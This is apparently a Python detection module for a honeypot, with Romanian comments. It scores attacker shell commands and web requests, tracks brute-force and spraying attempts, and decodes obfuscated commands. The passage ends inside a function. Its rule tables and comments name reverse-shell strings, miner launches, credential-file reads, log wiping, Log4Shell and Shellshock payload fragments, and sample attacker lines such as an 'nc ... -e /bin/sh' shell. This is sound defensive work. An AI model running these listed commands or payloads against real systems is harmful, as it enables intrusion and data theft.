import base64
import binascii
import bisect
import hashlib
import ipaddress
import re
from collections import namedtuple
from datetime import datetime, timedelta, timezone
from urllib.parse import unquote_plus

from events import parse_time, content_id
from scoring import score_to_severity
from geo import geo_lookup
from recommendations import recommend
from attack_techniques import technique_for
from tags import event_tags
from texts import (RULE_LABELS, REASON_TEMPLATES, COMMAND_TEMPLATE, HTTP_TEMPLATE,
                   HTTP_FIELD_TEMPLATE, HTTP_FIELD_LABELS, SECRET_LABELS, UNKNOWN)

# fiecare regula are PUNCTE, nu o severitate fixa. Punctele spun cat de grav e pasul
# din lantul de atac. Severitatea iese la final din punctele adunate (vezi scoring.py).
#
# Se verifica TOATE regulile si ramane cea cu cele mai multe puncte (la egalitate, prima din tabel):
# "chmod +x x; crontab c" e persistenta (45), nu doar "face un fisier executabil" (20).
#
# Fiecare regula are si un COD fix (ex. "reverse_shell"). Codul se salveaza; textul afisat
# se face din cod abia la afisare (texts.py), ca sa-l putem schimba fara sa stricam datele.

# verdictul: e periculos?, cate puncte, codul regulii, detaliile ei (ce s-a gasit, cate parole...)
Verdict = namedtuple("Verdict", ["is_threat", "score", "rule", "details"])
NOT_A_THREAT = Verdict(False, 0, None, {})

TARGET_USERS = [
    "root", "admin", "administrator", "guest", "test", "support", "oracle", "postgres"
]

# (text cautat oriunde in comanda, puncte, codul regulii)
# Comanda e cautata cu litere mici si cu spatiile multiple facute unul ("bash  -i" -> "bash -i").
COMMAND_PATTERNS = [
    ("/dev/tcp/", 50, "reverse_shell"),
    ("/dev/udp/", 50, "reverse_shell"),
    ("bash -i", 50, "reverse_shell"),
    ("nc -e", 50, "reverse_shell"),
    ("-e /bin/sh", 50, "reverse_shell"),           # nc 1.2.3.4 4444 -e /bin/sh
    ("-e /bin/bash", 50, "reverse_shell"),
    # minerul pornit: adresa pool-ului (stratum+tcp://, stratum+ssl://) sau optiunea xmrig
    ("stratum+", 45, "cryptominer"),
    ("--donate-level", 45, "cryptominer"),
    ("/etc/shadow", 35, "read_shadow"),
    # sterge restrictiile de acces: "echo > /etc/hosts.deny" (atacul de 22 de secunde, SANS ISC)
    ("hosts.deny", 35, "firewall_tamper"),
    ("iptables -f", 35, "firewall_tamper"),
    ("iptables --flush", 35, "firewall_tamper"),
    ("ufw disable", 35, "firewall_tamper"),
    ("systemctl stop firewalld", 35, "firewall_tamper"),
    # sesiunea Telegram Desktop (~/.local/share/TelegramDesktop/tdata): cu ea intri in cont fara parola.
    # Nu "tdata" simplu: e si in "metadata".
    ("telegramdesktop", 25, "credential_harvest"),
    ("/tdata", 25, "credential_harvest"),
    (" tdata", 25, "credential_harvest"),
    # modemuri GSM si SMS-urile primite (coduri 2FA)
    ("/dev/ttygsm", 25, "sms_harvest"),
    ("/var/spool/sms", 25, "sms_harvest"),
    ("smsd.conf", 25, "sms_harvest"),
    ("rm -rf /var/log", 30, "clear_logs"),
    ("rm -fr /var/log", 30, "clear_logs"),
    ("rm -f /var/log", 30, "clear_logs"),
    ("/dev/null > /var/log", 30, "clear_logs"),    # cat /dev/null > /var/log/wtmp
    ("/dev/null >/var/log", 30, "clear_logs"),
    ("base64 -d", 30, "decode_payload"),
    ("base64 --decode", 30, "decode_payload"),
    ("python -c", 30, "python_exec"),
    ("python3 -c", 30, "python_exec"),
    ("perl -e", 30, "perl_exec"),
    ("/etc/passwd", 25, "read_passwd"),
    ("history -c", 25, "clear_history"),
    ("unset histfile", 25, "clear_history"),       # nu se mai scrie istoricul deloc
    ("histfile=/dev/null", 25, "clear_history"),
    ("chmod +x", 20, "make_executable"),
    ("chmod u+x", 20, "make_executable"),
    ("chmod a+x", 20, "make_executable"),
    ("chmod 777", 20, "make_executable"),
    ("chmod 755", 20, "make_executable"),
    ("nohup", 20, "background_process"),
    # verifica daca e intr-un honeypot (cauta numele capcanelor cunoscute)
    ("honeypot", 15, "honeypot_check"),
    ("cowrie", 15, "honeypot_check"),
    ("kippo", 15, "honeypot_check"),
    ("\\x", 10, "shell_probe"),
    ("/proc/cpuinfo", 8, "hardware_discovery"),
]

# (cuvant intreg din comanda, puncte, codul regulii)
COMMAND_WORDS = [
    ("sshpass", 40, "lateral_movement"),   # viermii SSH: sshpass -p parola ssh root@urmatorul_ip
    ("chattr", 30, "attribute_change"),    # chattr -ia .ssh (ca sa scrie cheia), chattr +i (ca sa nu fie sters)
    ("wget", 30, "download_command"),
    ("curl", 30, "download_command"),
    ("tftp", 30, "download_command"),
    ("ftpget", 30, "download_command"),   # BusyBox: ftpget host fisier
    ("nc", 30, "netcat"),
    ("ncat", 30, "netcat"),
    ("netcat", 30, "netcat"),
    ("socat", 30, "netcat"),
    ("nmap", 25, "network_scan"),
    ("masscan", 25, "network_scan"),
    ("zmap", 25, "network_scan"),
    ("busybox", 8, "busybox_probe"),
    # inainte de un miner: cate procesoare, ce model, are placa NVIDIA? (lspci | grep -i nvidia)
    ("nproc", 8, "hardware_discovery"),
    ("lscpu", 8, "hardware_discovery"),
    ("lspci", 8, "hardware_discovery"),
    ("nvidia-smi", 8, "hardware_discovery"),
    ("whoami", 6, "user_discovery"),
    ("id", 6, "user_discovery"),
    ("uname", 6, "system_discovery"),
]

# (programul pornit, puncte, codul regulii): doar ca NUME DE COMANDA, la inceputul ei sau dupa ; | &&.
# Nu ca orice cuvant: "cat /etc/passwd" nu schimba nicio parola, "echo root:x | chpasswd" da.
COMMAND_NAMES = [
    # minerul insusi: "./xmrig -o ...", "nohup ./minerd &". Nu ca orice cuvant: "pkill -f xmrig" il OPRESTE
    ("xmrig", 45, "cryptominer"),
    ("minerd", 45, "cryptominer"),
    ("cpuminer", 45, "cryptominer"),
    ("useradd", 35, "account_create"),    # cont nou, al lui (useradd -o -u 0 = alt root)
    ("adduser", 35, "account_create"),
    ("passwd", 30, "password_change"),
    ("chpasswd", 30, "password_change"),
    ("usermod", 30, "password_change"),   # usermod -p / -aG sudo: schimba un cont existent
    ("update-rc.d", 45, "boot_persistence"),
]

# Persistenta = SCRIE intr-un loc care porneste comenzi singur. "crontab -l" sau "cat /etc/rc.local"
# doar CITESC: e recunoastere (6p), nu persistenta (45p). Inainte, orice "crontab" era CRITICAL.
# (bucata din cale, codul regulii)
PERSISTENCE_PLACES = [
    ("/etc/cron", "cron_persistence"),          # /etc/crontab, /etc/cron.d/, /etc/cron.hourly/
    ("/var/spool/cron", "cron_persistence"),
    ("authorized_keys", "ssh_key_persistence"),
    ("rc.local", "boot_persistence"),
    ("/etc/init.d/", "boot_persistence"),
    ("/etc/systemd/system", "service_persistence"),
    ("/lib/systemd/system", "service_persistence"),
]
PERSISTENCE_RULES = {"cron_persistence", "ssh_key_persistence", "boot_persistence", "service_persistence"}
POINTS_PERSISTENCE = 45
POINTS_PERSISTENCE_CHECK = 6
# programele care doar citesc / cauta (fara ">" spre locul de persistenta)
READ_TOOLS = {"cat", "ls", "head", "tail", "less", "more", "grep", "egrep", "stat", "file", "wc", "find"}

# cauta sau opreste minerii concurenti (ps | grep '[Mm]iner', pkill -f xmrig): o unealta de procese
# si numele unui miner in aceeasi bucata de comanda. Fara regex: textul vine de la atacator,
# iar un regex cu .*? intre doua cuvinte poate fi facut sa ruleze minute intregi pe 100 KB de text.
PROCESS_TOOLS = {"grep", "egrep", "pgrep", "pkill", "killall"}
MINER_NAMES = ["[mm]iner", "miner", "xmrig", "kinsing", "kdevtmpfsi", "c3pool"]
POINTS_COMPETITOR = 15

# programele care pornesc alta comanda: "sudo passwd" ruleaza passwd
WRAPPERS = {"sudo", "busybox", "nohup", "exec", "command", "env", "nice", "time", "timeout", "xargs"}

# Log4Shell ascuns, cum il trimit scanerele reale: ${${lower:j}ndi:...}, ${${::-j}${::-n}${::-d}${::-i}:...},
# ${jn${lower:d}i:...}. Log4j inlocuieste intai ${...} din interior, deci tot "jndi:" iese.
LOG4SHELL = [
    ("${jndi:", 50, "web_log4shell"),
    ("${${", 50, "web_log4shell"),
    ("${::-", 50, "web_log4shell"),
    ("${lower:", 50, "web_log4shell"),
    ("${upper:", 50, "web_log4shell"),
]

# (text cautat in cererea web decodata, puncte, codul regulii): in adresa si in body-ul cererii
HTTP_RULES = LOG4SHELL + [
    # comanda de descarcare injectata: /cgi-bin/;wget http://..., /shell?cd /tmp;wget ...,
    # sau in body (GPON, Huawei HG532: POST cu "dest_host=`wget http://...`")
    ("wget", 30, "web_command_injection"),
    ("curl", 30, "web_command_injection"),
    ("tftp", 30, "web_command_injection"),
    # CVE-2024-4577 (PHP-CGI pe Windows), folosit de Redtail: ?%ADd+allow_url_include=1+%ADd+auto_prepend_file=php://input
    ("allow_url_include", 45, "web_php_cgi"),
    ("auto_prepend_file", 45, "web_php_cgi"),
    ("union select", 25, "web_sql_injection"),
    ("union all select", 25, "web_sql_injection"),
    ("' or '", 25, "web_sql_injection"),
    ("or 1=1", 25, "web_sql_injection"),
    ("cmd=", 25, "web_command_injection"),
    ("eval(", 25, "web_code_injection"),
    ("/etc/shadow", 20, "web_shadow_probe"),
    ("shell.php", 15, "web_webshell_probe"),
    ("../", 15, "web_path_traversal"),
    ("<script>", 12, "web_xss"),
    (".env", 12, "web_env_probe"),
    (".git/config", 12, "web_git_probe"),
    ("wp-login.php", 6, "web_wordpress_probe"),
    ("phpmyadmin", 6, "web_phpmyadmin_probe"),
    ("actuator", 6, "web_actuator_probe"),
]

# In User-Agent cautam doar exploit-urile trimise prin headere. Nu si "wget" / "curl":
# "curl/8.5.0" sau "Wget/1.21" e numele uneltei care face cererea, nu o comanda injectata.
HEADER_RULES = LOG4SHELL + [
    ("() {", 50, "web_shellshock"),   # functie bash in header: () { :; }; /bin/sh -c ...
]
HTTP_RULE_CODES = {rule for _, _, rule in HTTP_RULES + HEADER_RULES}

# unde cautam intr-o cerere web: (campul din payload_details, codul locului, regulile)
# Locul "path" nu se salveaza in detaliile alertei (alertele vechi nu-l au); celelalte da.
HTTP_FIELDS = [
    ("http_path", "path", HTTP_RULES),
    ("http_user_agent", "user_agent", HEADER_RULES),
    ("raw_data", "body", HTTP_RULES),   # body-ul (max 4KB, fara parole); vezi request_line()
]


def request_line(payload):
    """Linia unei cereri pe care serverul n-a putut-o citi ('GET /a;wget http://x HTTP/1.1', cu spatii
    necodate): agentul n-are metoda si calea, pune toata linia in raw_data. Atunci raw_data e ruta."""
    if text_of(payload, "http_method") or text_of(payload, "http_path"):
        return ""
    return text_of(payload, "raw_data")

# puncte pentru lucruri care nu vin din tabele
POINTS_DOWNLOAD = 40          # a descarcat ceva (are link in comanda)
POINTS_SUCCESS_LOGIN = 45     # a intrat (parola a mers)
POINTS_CRITICAL_USER = 8      # a incercat un cont ca root (o singura incercare)
POINTS_PORT_PROBE = 2         # o atingere de port
BRUTE_BASE = 20               # brute force: 20 + numarul de parole gresite, maxim 50
BRUTE_MAX = 50
POINTS_HONEYTOKEN_READ = 20   # citeste un fisier-momeala (MEDIUM)
POINTS_HONEYTOKEN_LOGIN = 50  # foloseste un secret-momeala: cineva a citit fisierul inainte (CRITICAL)
POINTS_HONEYPOT_PROBE = 15    # login de test: o capcana care accepta orice parola se da de gol (MEDIUM)
POINTS_SPRAY = 15             # brute force distribuit pe acelasi cont (MEDIUM)

# Brute force distribuit: multe IP-uri impart acelasi dictionar si fiecare se opreste dupa 1-2 parole,
# ca sa nu treaca de pragul de brute force pe IP. Il vedem pe CONT: cate IP-uri "linistite"
# (cel mult SPRAY_QUIET parole gresite in 10 minute) au incercat acelasi cont.
SPRAY_IPS = 20
SPRAY_QUIET = 2

# user / parola care nu pot fi valide: daca honeypot-ul le accepta, atacatorul stie ca e o capcana
# (SANS ISC: "honeypot" / "indexer", "admin" / "definitely_not_valid_creds")
HONEYPOT_PROBE_MARKERS = ["honeypot", "not_valid", "notvalid", "invalid"]

# Honeytokens: secrete care exista DOAR in fisierele agentului (honeypot-agent/internal/vfs/fs.go).
# Cine le trimite la un login le-a citit de acolo (el sau alt IP din aceeasi campanie).
# Daca se schimba in fs.go, schimba-le si aici (test_honeytokens_match_the_agent verifica).
# (secretul, fisierul in care e, codul secretului - textul e in texts.py)
HONEYTOKENS = [
    ("w7Kq2mVx9pLz", "hostapd.conf", "wifi_password"),    # wifiPassphrase
    ("Rp4tHx92kQ", "chap-secrets", "pppoe_password"),     # pppoePassword
    ("2210417553", "chap-secrets", "pppoe_account"),      # pppoeUser
]

# Fisierele cu secretele. Cautam doar numele, nu calea: "cd /etc/ppp; cat chap-secrets".
HONEYTOKEN_FILES = [
    ("hostapd.conf", "wifi_password"),
    ("chap-secrets", "pppoe_account"),
]


def text_of(obj, key):
    """Campul ca text; "" daca lipseste sau nu e text (un eveniment ciudat nu ne mai opreste)."""
    value = obj.get(key)
    if isinstance(value, str):
        return value
    return ""


def is_internal(event):
    """True daca atacul vine dintr-o retea privata (192.168.x, 10.x, 127.x...)."""
    ip = text_of(event, "source_ip").strip()
    if ip == "":
        return False
    try:
        return ipaddress.ip_address(ip).is_private
    except ValueError:
        return False


def command_words(cmd):
    """'cd /tmp; /bin/busybox wget x' -> ['cd', 'tmp', 'busybox', 'wget', 'x']"""
    for separator in [";", "&", "|"]:
        cmd = cmd.replace(separator, " ")
    words = []
    for word in cmd.split():
        name = word.split("/")[-1]
        if name != "":
            words.append(name)
    return words


def program_of(part):
    """(cuvantul, numele) programului pornit de o bucata de comanda, fara sudo / busybox / VAR=x:
    'sudo /usr/sbin/chpasswd' -> ('/usr/sbin/chpasswd', 'chpasswd'); ('', '') daca nu e niciunul."""
    for word in part.split():
        word = word.strip("\"'(){}")
        name = word.split("/")[-1]
        if name in WRAPPERS or "=" in word or name.isdigit() or name.startswith("-"):
            continue   # "sudo -u x passwd", "timeout 10 x", "LANG=C passwd": cautam mai departe
        if name:
            return word, name
    return "", ""


HELP_FLAGS = {"--help", "-h", "--version", "-V"}
LOOKUP_TOOLS = {"which", "whereis", "type", "echo", "printf"}
PIPED_TO_SHELL = re.compile(r"\|\s*(?:/bin/)?(?:ba|a)?sh\b")


def tool_used(cmd, word):
    """Programul de descarcare word chiar descarca (are argumente), nu e doar cautat. Botii de pe Telnet
    (sesiuni reale, 2024) verifica ce unelte are masina: 'tftp; wget', 'wget --help || ftpget --help',
    'which wget', 'echo -e "\\x57\\x47\\x45\\x54"'."""
    shell_runs_text = PIPED_TO_SHELL.search(cmd) is not None
    for part in re.split(r"[;&|\n`]|\$\(", cmd):
        names = [w.strip("\"'(){}").split("/")[-1] for w in part.split()]
        if word not in names:
            continue
        program = program_of(part)[1]
        if names[:2] == ["command", "-v"] or (program in LOOKUP_TOOLS and not shell_runs_text):
            continue
        for i, name in enumerate(names):
            if name == word and i + 1 < len(names) and names[i + 1] not in HELP_FLAGS:
                return True
    return False


def command_names(cmd):
    """Programele pornite de o comanda (primul cuvant dupa ; | & sau $( ):
    'echo root:x | /usr/sbin/chpasswd' -> ['echo', 'chpasswd'];  'cat /etc/passwd' -> ['cat']"""
    names = []
    for part in re.split(r"[;&|\n`]|\$\(", cmd):
        name = program_of(part)[1]
        if name:
            names.append(name)
    return names


def check_persistence(cmd):
    """Scrie undeva de unde pornesc comenzi singure (45p) sau doar se uita acolo (persistence_check, 6p)?
    '(crontab -l; echo x) | crontab -' -> cron_persistence;  'crontab -l' -> persistence_check"""
    verdict = NOT_A_THREAT
    for part in re.split(r"[;&|\n]", cmd):
        word, name = program_of(part)
        words = part.split()
        rule = match = None
        if name == "crontab":
            # -l doar listeaza; "crontab -", "crontab fisier", -e, -r schimba ce ruleaza cron
            rule = "persistence_check" if "-l" in words else "cron_persistence"
            match = "crontab"
        elif name == "systemctl" and "enable" in words:
            rule, match = "service_persistence", "systemctl enable"
        else:
            for place, place_rule in PERSISTENCE_PLACES:
                if place not in part or place in word:
                    continue   # "/etc/init.d/iptables stop" ruleaza scriptul, nu scrie unul nou
                written = any(place in target for target in part.split(">")[1:])
                rule = "persistence_check" if name in READ_TOOLS and not written else place_rule
                match = place
                break
        if rule is not None:
            points = POINTS_PERSISTENCE_CHECK if rule == "persistence_check" else POINTS_PERSISTENCE
            verdict = stronger(verdict, Verdict(True, points, rule, {"match": match}))
    return verdict


def is_persistence(cmd):
    """True daca comanda scrie un loc de persistenta (sessions.py: etapa 'persistence')."""
    return check_persistence(cmd).rule in PERSISTENCE_RULES


def same_spacing(text):
    """Litere mici si un singur spatiu intre cuvinte: 'Bash  -i\\n' -> 'bash -i'"""
    return " ".join(text.lower().split())


# --- comenzi ascunse ---------------------------------------------------------
# Botii isi ascund cuvintele de regulile simple: w"g"et, w\get, ${IFS} in loc de spatiu,
# $'\x77\x67\x65\x74', sau toata comanda in base64 ("echo d2dldC4u | base64 -d | sh").
# Regulile se verifica si pe textul descoperit; o alerta gasita asa are "decoded" in detalii.

# Fiecare regex de aici merge liniar (fara .* nelimitat intre doua cuvinte): textul e al atacatorului.
IFS = re.compile(r"\$\{IFS[^}]{0,16}\}|\$IFS(?![A-Za-z0-9_])")  # ${IFS}, ${IFS%??}, $IFS
EMPTY = re.compile(r"\$(?:[0-9@*]|\{[0-9@*]\})|\$\(\)|``")      # $@ $1 ${9} $() ``: nu adauga nimic
HEX = re.compile(r"\\x([0-9a-fA-F]{2})")
OCTAL = re.compile(r"\\0?([0-7]{3})")
BASE64_BLOB = re.compile(r"[A-Za-z0-9+/]{16,}={0,2}")
URL = re.compile(r"(?:https?|ftp|tftp)://[^\s'\"`;|&<>()]+", re.IGNORECASE)
MAX_BLOBS = 8           # cate bucati base64 decodam dintr-o comanda
MAX_BLOB_SIZE = 20000   # si cat de mari (comanda vine de la atacator: nu-i decodam orice)
# cuvant lipit din variabile: "a=wg;b=et;$a$b http://x" -> "wget http://x". Doar valori fara $ si spatii;
# doua treceri (b=${a}et); cel mult MAX_VARIABLES variabile si MAX_GROWTH caractere in plus pe trecere,
# altfel "a=xxx..." folosit de 10.000 de ori ar face din 20 KB cativa MB.
ASSIGNMENT = re.compile(r"(?<![\w$])([A-Za-z_]\w{0,31})=([^\s;&|`$()<>{}]{1,200})")
VARIABLE = re.compile(r"\$\{([A-Za-z_]\w{0,31})\}|\$([A-Za-z_]\w{0,31})")
MAX_VARIABLES = 32
MAX_GROWTH = 4096


def unobfuscate(text):
    """Comanda fara trucurile de mai sus (pastreaza literele mari: base64 tine cont de ele).
    'w"g"et${IFS}http://x' -> 'wget http://x';  "$'\\x77get'" -> 'wget'"""
    text = HEX.sub(lambda m: chr(int(m.group(1), 16)), text)
    text = OCTAL.sub(lambda m: chr(int(m.group(1), 8)), text)
    text = IFS.sub(" ", text)
    text = EMPTY.sub("", text)
    text = text.replace("$'", "'").replace('"', "").replace("'", "")
    text = text.replace("\\n", " ").replace("\\t", " ").replace("\\r", " ")
    text = re.sub(r"\\(?=\S)", "", text)   # w\g\et -> wget
    for _ in range(2):
        text = expand_variables(text)
    return text


def expand_variables(text):
    """Pune valorile variabilelor definite in comanda: 'a=wg;b=et;$a$b' -> 'a=wg;b=et;wget'.
    O variabila nedefinita aici ($HOME, $PATH) ramane cum e."""
    values = {}
    for name, value in ASSIGNMENT.findall(text):
        if name in values or len(values) < MAX_VARIABLES:
            values[name] = value
    if not values:
        return text
    budget = [MAX_GROWTH]

    def value_of(match):
        value = values.get(match.group(1) or match.group(2))
        if value is None or len(value) > budget[0]:
            return match.group(0)
        budget[0] -= len(value)
        return value

    return VARIABLE.sub(value_of, text)


def decode_base64(text):
    """Bucatile base64 din comanda care se decodeaza in text: 'echo d2dldA== | base64 -d' -> ['wget']"""
    found = []
    for blob in BASE64_BLOB.findall(text)[:MAX_BLOBS]:
        if len(blob) > MAX_BLOB_SIZE:
            continue
        try:
            decoded = base64.b64decode(blob + "=" * (-len(blob) % 4), validate=True).decode("utf-8")
        except (binascii.Error, ValueError):   # nu e base64 sau nu e text (UnicodeDecodeError e ValueError)
            continue
        readable = sum(1 for ch in decoded if ch.isprintable() or ch in "\n\r\t")
        if decoded.strip() and readable >= 0.9 * len(decoded):
            found.append(decoded)
    return found


def reveal(command, depth=2):
    """Ce ascunde o comanda: textul fara trucuri + ce e decodat din base64 (si din base64 in base64).
    [] daca nu ascunde nimic."""
    found = []
    plain = unobfuscate(command)
    if plain != command:
        found.append(plain)
    low = command.lower()
    if depth > 0 and ("base64" in low or "b64decode" in low):
        for decoded in decode_base64(plain):
            found.append(decoded)
            found.extend(reveal(decoded, depth - 1))
    return found


def revealed_commands(command):
    """reveal(), cu litere mici si spatii ca la reguli, fara repetitii si fara textul comenzii insesi."""
    seen = {same_spacing(command)}
    result = []
    for text in reveal(command):
        text = same_spacing(text)
        if text not in seen:
            seen.add(text)
            result.append(text)
    return result


def hidden_urls(command):
    """Adresele care apar doar in textul descoperit (serverul de malware ascuns in base64)."""
    visible = command.lower()
    found = []
    for text in reveal(command):
        for url in URL.findall(text):
            if url.lower() not in visible and url not in found:
                found.append(url)
    return found


def unquote_deep(text):
    """Decodeaza cererea web de doua ori ('%252e' -> '%2e' -> '.'); '+' e spatiu ca in formulare:
    '?id=1+union+select' -> '?id=1 union select'."""
    once = unquote_plus(text)
    twice = unquote_plus(once)
    return same_spacing(twice)


def honeytoken_files_read(command):
    """Fisierele-momeala pe care le citeste o comanda: 'cat /etc/ppp/chap-secrets' -> ['chap-secrets']"""
    low = command.lower()
    found = []
    for name, _ in HONEYTOKEN_FILES:
        if name in low:
            found.append(name)
    return found


def honeytokens_used(text):
    """Secretele-momeala dintr-un user sau o parola: [(secret, fisier, cod)].
    Le cautam in tot textul: unii le copiaza cu tot cu ghilimele ("Rp4tHx92kQ")."""
    found = []
    for token in HONEYTOKENS:
        if token[0] in text:
            found.append(token)
    return found


def stronger(first, second):
    """Dintre doua verdicte il pastreaza pe cel cu mai multe puncte."""
    if second.score > first.score:
        return second
    return first


class BruteForceTracker:
    """Tine minte, pentru fiecare IP, la ce ore a gresit parola (sortate, de la veche la noua).

    Tine minte si, pentru fiecare cont, ce IP-uri l-au incercat (brute force distribuit).
    Sta in RAM; la pornire se reface din login-urile din ultimele 10 minute (engine.py)."""

    def __init__(self, threshold=5, window_seconds=600, spray_ips=SPRAY_IPS):
        self.threshold = threshold
        self.window = timedelta(seconds=window_seconds)
        self.spray_ips = spray_ips
        self.failures = {}
        self.reported_until = {}
        # cont -> {ip: orele ultimelor lui greseli pe cont, sortate, cel mult SPRAY_QUIET + 1}
        self.by_user = {}
        self.user_reported_until = {}
        self.calls = 0

    def add_failure(self, ip, when):
        """Noteaza o parola gresita. Intoarce cate a avut IP-ul in cele 10 minute din jurul ei.

        Orele stau sortate, deci numaratul e o cautare binara, nu o trecere prin toata lista:
        un IP cu 50 de parole/s are 30.000 in fereastra (masurat: 5 ms -> cateva microsecunde
        pe parola; inainte, 4 astfel de IP-uri ocupau tot procesorul containerului)."""
        times = self.failures.setdefault(ip, [])
        bisect.insort(times, when)
        # uitam ce e mai vechi de 10 minute fata de cea mai noua greseala a IP-ului
        too_old = bisect.bisect_left(times, times[-1] - self.window)
        if too_old:
            del times[:too_old]

        self.calls += 1
        if self.calls % 1000 == 0:
            self.forget_old(when)

        return bisect.bisect_right(times, when + self.window) - bisect.bisect_left(times, when - self.window)

    def add_user_failure(self, user, ip, when):
        """Noteaza o parola gresita pe un cont. Intoarce cate IP-uri "linistite" au incercat contul in cele
        10 minute de dinainte, sau 0 daca IP-ul asta nu e linistit (pe el il prinde brute force-ul pe IP).

        Fiecare IP tine doar ultimele SPRAY_QUIET + 1 ore: atat ajunge ca sa stim daca e linistit,
        si un IP cu 30.000 de parole nu umple memoria."""
        ips = self.by_user.setdefault(user, {})
        times = ips.setdefault(ip, [])
        bisect.insort(times, when)
        del times[:-(SPRAY_QUIET + 1)]
        since = when - self.window
        if count_between(times, since, when) > SPRAY_QUIET:
            return 0
        quiet = 0
        for other in ips.values():
            if 0 < count_between(other, since, when) <= SPRAY_QUIET:
                quiet += 1
        return quiet

    def should_report(self, ip, when):
        """True cel mult o data la 10 minute pentru acelasi IP."""
        return self.once_per_window(self.reported_until, ip, when)

    def should_report_user(self, user, when):
        """True cel mult o data la 10 minute pentru acelasi cont (brute force distribuit)."""
        return self.once_per_window(self.user_reported_until, user, when)

    def once_per_window(self, reported, key, when):
        until = reported.get(key)
        if until is not None and when < until:
            return False
        reported[key] = when + self.window
        return True

    def forget_old(self, now):
        """Uita IP-urile (si conturile) fara nicio parola gresita in ultimele 10 minute."""
        for ip in list(self.failures.keys()):
            last = self.failures[ip][-1]
            if now - last > self.window:
                del self.failures[ip]
                self.reported_until.pop(ip, None)
        for user in list(self.by_user.keys()):
            ips = self.by_user[user]
            for ip in [ip for ip, times in ips.items() if now - times[-1] > self.window]:
                del ips[ip]
            if not ips:
                del self.by_user[user]
                self.user_reported_until.pop(user, None)

    def minutes(self):
        return int(self.window.total_seconds() // 60)

    def snapshot(self, ips, users=()):
        """Starea unor IP-uri si conturi inainte de un lot, ca s-o punem la loc daca lotul nu se poate salva."""
        states = {}
        for ip in ips:
            failures = self.failures.get(ip)
            states[ip] = (list(failures) if failures is not None else None, self.reported_until.get(ip))
        user_states = {}
        for user in users:
            ips_of_user = self.by_user.get(user)
            copy = None if ips_of_user is None else {ip: list(times) for ip, times in ips_of_user.items()}
            user_states[user] = (copy, self.user_reported_until.get(user))
        return states, user_states, self.calls

    def restore(self, saved):
        """Pune la loc ce a salvat snapshot(): lotul nesalvat nu mai conteaza la brute force."""
        states, user_states, calls = saved
        for ip, (failures, until) in states.items():
            put_back(self.failures, ip, failures)
            put_back(self.reported_until, ip, until)
        for user, (ips_of_user, until) in user_states.items():
            put_back(self.by_user, user, ips_of_user)
            put_back(self.user_reported_until, user, until)
        self.calls = calls


def count_between(times, start, end):
    """Cate ore din lista sortata sunt intre start si end (inclusiv)."""
    return bisect.bisect_right(times, end) - bisect.bisect_left(times, start)


def put_back(table, key, value):
    """table[key] = value; None = cheia nu exista."""
    if value is None:
        table.pop(key, None)
    else:
        table[key] = value


def alert_id_for(event_id):
    """Id-ul alertei, din id-ul evenimentului (un eveniment da cel mult o alerta)."""
    return hashlib.sha256(f"alert:{event_id}".encode("utf-8")).hexdigest()[:32]


def build_alert(event, verdict):
    """Alerta care se SALVEAZA: id-ul ei, id-ul evenimentului, verdictul (coduri) si locatia.

    Fara copia evenimentului (comanda, raw_data, user-agent): pe ele le adauga alert_view la afisare.
    Raman doar cateva campuri mici, ca sa putem cauta si numara alerte fara eveniment
    (dupa IP, protocol, ora, sesiune)."""
    event_id = event.get("event_id") or content_id(event)
    return {
        "alert_id": alert_id_for(event_id),
        "event_id": event_id,
        "timestamp": event.get("timestamp"),
        "source_ip": event.get("source_ip"),
        "protocol": event.get("protocol"),
        "event_type": event.get("event_type"),
        "session_id": event.get("session_id"),
        "rule": verdict.rule,
        "details": dict(verdict.details),
        "score": verdict.score,
        "severity": score_to_severity(verdict.score),
        "processed_at": datetime.now(timezone.utc).isoformat(),
        "geo": geo_lookup(text_of(event, "source_ip")),
    }


def describe(rule, details, event):
    """Textul unei alerte, facut din codul regulii, detalii si eveniment."""
    payload = event.get("payload_details") or {}
    creds = event.get("credentials") or {}
    fields = {
        "label": RULE_LABELS.get(rule, rule),
        "command": text_of(payload, "command").lower().strip(),
        "url": text_of(payload, "extracted_url"),
        "path": text_of(payload, "http_path") or request_line(payload),
        "user": text_of(creds, "username").strip().lower(),
        "password": text_of(creds, "password"),
        "port": event.get("target_port", "?"),
    }
    fields.update(details)
    if "secret" in details:
        fields["secret"] = SECRET_LABELS.get(details["secret"], details["secret"])
    if "field" in details:
        fields["field"] = HTTP_FIELD_LABELS.get(details["field"], details["field"])
    if rule == "file_download" and fields["url"] == "":
        fields["url"] = UNKNOWN

    if rule in REASON_TEMPLATES:
        template = REASON_TEMPLATES[rule]
    elif rule in HTTP_RULE_CODES:
        template = HTTP_FIELD_TEMPLATE if "field" in details else HTTP_TEMPLATE
    else:
        template = COMMAND_TEMPLATE
    return template.format_map(fields)


def alert_view(alert, event=None):
    """Alerta asa cum o vede dashboard-ul: evenimentul + alerta + textele facute din coduri."""
    if "rule" not in alert:
        # alerta veche (dinainte de coduri): e deja o copie a evenimentului, cu textele in ea
        view = dict(alert)
        view.setdefault("alert_id", content_id(alert))
        return view

    view = dict(event or {})
    view.update(alert)
    view["alert_reason"] = describe(alert["rule"], alert.get("details") or {}, view)
    view["recommendation"] = recommend(alert["rule"])
    found = technique_for(alert["rule"])
    view["technique"] = found[0] if found else None
    view["technique_name"] = found[1] if found else None
    # facute la afisare, din eveniment: uneltele (User-Agent) si botii cunoscuti, comanda decodata
    view["tags"] = event_tags(view)
    hidden = reveal(text_of(view.get("payload_details") or {}, "command"))
    view["decoded_command"] = "\n".join(hidden) if hidden else None
    return view


def check_command(event):
    payload = event.get("payload_details") or {}
    raw = text_of(payload, "command")
    cmd = same_spacing(raw)
    url = text_of(payload, "extracted_url")
    # citirea unui fisier-momeala nu se pierde in spatele unei reguli mai slabe (uname, id),
    # dar nici nu acopera una mai grava (cat chap-secrets | nc ... ramane netcat)
    verdict = stronger(command_rules(cmd, url), check_honeytoken_read(cmd))

    # textul ascuns (w"g"et, ${IFS}, base64): castiga doar daca e mai grav decat ce se vede
    for text in revealed_commands(raw):
        found = stronger(command_rules(text, ""), check_honeytoken_read(text))
        for link in URL.findall(text):
            if link.lower() not in cmd:
                found = stronger(found, Verdict(True, POINTS_DOWNLOAD, "download_attempt", {"url": link}))
        if found.score > verdict.score:
            verdict = found._replace(details={**found.details, "decoded": True})
    return verdict


def check_honeytoken_read(cmd):
    for name, secret in HONEYTOKEN_FILES:
        if name in cmd:
            return Verdict(True, POINTS_HONEYTOKEN_READ, "honeytoken_read", {"file": name, "secret": secret})
    return NOT_A_THREAT


def command_rules(cmd, url):
